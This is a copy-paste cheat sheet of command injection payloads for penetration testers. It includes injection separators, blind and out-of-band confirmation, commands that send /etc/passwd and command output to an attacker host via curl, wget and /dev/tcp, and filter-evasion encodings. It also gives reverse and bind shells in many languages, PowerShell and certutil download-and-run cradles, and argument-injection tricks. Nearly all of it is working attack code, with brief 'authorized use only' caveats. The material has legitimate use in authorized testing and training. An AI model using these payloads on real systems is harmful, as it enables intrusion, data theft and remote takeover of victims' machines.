# Payloads & Cheat Sheet (copy-paste)

Scoped, copy-paste payloads. Replace placeholders: `‹LHOST›`/`‹LPORT›` = your
listener, `‹YOUR-HOST›` = your web host, `‹ID›.oast.site` = your collaborator. Prove
with `id`/`sleep`/OAST; **reverse/bind shells are lab/authorized-use only**.

Legend: `‹…›` placeholder · `★` high-signal.

---

## 1 — Separators matrix (drop after a valid first value, e.g. `127.0.0.1`)

```
Unix:     ;cmd      |cmd      ||cmd      &cmd      &&cmd      `cmd`      $(cmd)      <newline>cmd
Windows:  &cmd      |cmd      ||cmd      &&cmd                                      (NO ; NO backtick)
URL-enc:  %3Bcmd    %7Ccmd    %26cmd     %0acmd(LF)   %0d%0acmd(CRLF)   %60cmd%60   %24%28cmd%29
```
Quick spray set (one per line, inject each):
```
; id
| id
|| id
& id
&& id
`id`
$(id)
%0aid
%0a id %0a
127.0.0.1; id
127.0.0.1 | id
127.0.0.1 & ping -c 10 127.0.0.1 &
```

## 2 — Detection / blind confirm

```
; id                                   # in-band
; expr 131071 \* 65537                 # non-fakeable compute → 8589803519
; sleep 10                             # time (vs ; sleep 0 baseline)
& ping -c 10 127.0.0.1 &               # time, no sleep (Unix)
& ping -n 10 127.0.0.1 &               # time (Windows)
; nslookup ‹ID›.oast.site              # OOB DNS confirm
; curl http://‹ID›.oast.site/          # OOB HTTP confirm
& whoami > /var/www/static/o.txt &     # redirect oracle → GET /o.txt
```

## 3 — OOB exfiltration

```
; nslookup `whoami`.‹ID›.oast.site
; nslookup $(id|tr ' ' '-').‹ID›.oast.site
; curl $(id|base64|tr -d '='|tr 'A-Z' 'a-z').‹ID›.oast.site          # DNS-safe
; curl http://‹YOUR-HOST›/?x=$(id|base64 -w0)                         # HTTP GET
; curl -X POST --data-binary @/etc/passwd http://‹YOUR-HOST›/p        # HTTP file
; wget --post-file=/etc/passwd http://‹YOUR-HOST›/p
; cat /etc/passwd > /dev/tcp/‹YOUR-HOST›/80                           # bash raw socket
```
Conditional (read with only a clock):
```
; if [ "$(whoami|cut -c1)" = r ]; then sleep 10; fi
; [ $(printf %d "'$(id|cut -c1)") -gt 77 ] && sleep 5                 # binary search
```

## 4 — Spaceless / restricted (see `05`)

```
cat${IFS}/etc/passwd
cat$IFS$9/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
cat%09/etc/passwd
X=${PATH:0:1};cat ${X}etc${X}passwd          # no slash
cat ${HOME:0:1}etc${HOME:0:1}passwd
/???/??t /???/p??s??                         # no literal names (wildcard)
c''a''t /etc/passwd                          # keyword split
c\a\t /etc/passwd
echo aWQ=|base64 -d|sh                        # whole payload base64
$'\x69\x64'                                    # id via hex
$(rev<<<imaohw)                                # whoami reversed
```

## 5 — Reverse shells (Unix) — lab/authorized-use only

```bash
# bash /dev/tcp (no nc) ★
bash -i >& /dev/tcp/‹LHOST›/‹LPORT› 0>&1
# detached (blind-safe)
nohup bash -c 'bash -i >& /dev/tcp/‹LHOST›/‹LPORT› 0>&1' >/dev/null 2>&1 &
setsid sh -c 'exec bash -i >& /dev/tcp/‹LHOST›/‹LPORT› 0>&1'

# sh fallback (dash-safe)
sh -i >& /dev/tcp/‹LHOST›/‹LPORT› 0>&1

# netcat with -e
nc ‹LHOST› ‹LPORT› -e /bin/sh
ncat ‹LHOST› ‹LPORT› -e /bin/bash
# netcat WITHOUT -e (busybox/OpenBSD nc) — mkfifo
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ‹LHOST› ‹LPORT› >/tmp/f

# python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("‹LHOST›",‹LPORT›));[os.dup2(s.fileno(),f) for f in(0,1,2)];import pty;pty.spawn("/bin/bash")'
python  -c 'import socket,subprocess,os;s=socket.socket();s.connect(("‹LHOST›",‹LPORT›));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# perl
perl -e 'use Socket;$i="‹LHOST›";$p=‹LPORT›;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# php
php -r '$s=fsockopen("‹LHOST›",‹LPORT›);exec("/bin/sh -i <&3 >&3 2>&3");'
php -r '$s=fsockopen("‹LHOST›",‹LPORT›);$p=proc_open("/bin/sh -i",array(0=>$s,1=>$s,2=>$s),$pipes);'

# ruby
ruby -rsocket -e 'c=TCPSocket.new("‹LHOST›",‹LPORT›);loop{c.puts(`#{c.gets.chomp}`)}'

# socat (full TTY)
socat TCP:‹LHOST›:‹LPORT› EXEC:'bash -li',pty,stderr,setsid,sigint,sane

# awk
awk 'BEGIN{s="/inet/tcp/0/‹LHOST›/‹LPORT›";while(1){do{printf "> "|&s;s|&getline c;if(c){while((c|&getline o)>0)print o|&s;close(c)}}while(c!="exit")}}' /dev/null
```

### Bind shells (Unix)
```bash
nc -lvp ‹LPORT› -e /bin/sh
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -l ‹LPORT› >/tmp/f
python3 -c 'import socket,os,pty;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",‹LPORT›));s.listen(1);c,_=s.accept();[os.dup2(c.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
```

## 6 — Reverse shells (Windows) — lab/authorized-use only

```powershell
# PowerShell one-liner
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('‹LHOST›',‹LPORT›);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}"

# download-exec cradles
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://‹YOUR-HOST›/a.ps1')"
certutil -urlcache -f http://‹YOUR-HOST›/a.exe a.exe & a.exe
bitsadmin /transfer j http://‹YOUR-HOST›/a.exe %TEMP%\a.exe & %TEMP%\a.exe
mshta http://‹YOUR-HOST›/a.hta

# base64 encoded command
powershell -enc ‹base64-of-UTF16LE-command›
```

## 7 — Listeners & staging (on your box)

```bash
nc -lvnp ‹LPORT›                      # catch
rlwrap nc -lvnp ‹LPORT›               # with readline/history
socat file:`tty`,raw,echo=0 TCP-L:‹LPORT›   # full TTY catcher
python3 -m http.server 80             # serve stagers (s.sh, a.ps1, a.exe)
interactsh-client                     # OOB collaborator
```
TTY upgrade after catching a shell:
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'; export TERM=xterm
# Ctrl-Z ; stty raw -echo; fg ; (Enter)
```

## 8 — Argument injection quick hits (see `07`)

```
--checkpoint=1 --checkpoint-action=exec=id          # tar
-oProxyCommand=id;                                   # ssh
ext::sh -c id                                        # git clone
--upload-pack=id #                                   # git fetch/ls-remote
http://x/ -o /var/www/html/shell.php                 # curl write
--use-askpass=id http://0/                           # wget exec
. -exec sh -c id \; -quit                            # find
-- ‹userinput›                                       # the mitigation to test for
```

## 9 — Polyglots (spray many params/contexts at once)

```
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
```
⚑ A polyglot that triggers a delay tells you *something* is injectable; always follow
up with a targeted, minimal payload and manual confirmation before reporting.

> Keep listeners/collaborators on your own infra, point shells only at hosts you
> control, and prefer the smallest proof. Reverse/bind shells, writes and persistence
> are for labs or explicitly authorized engagements.
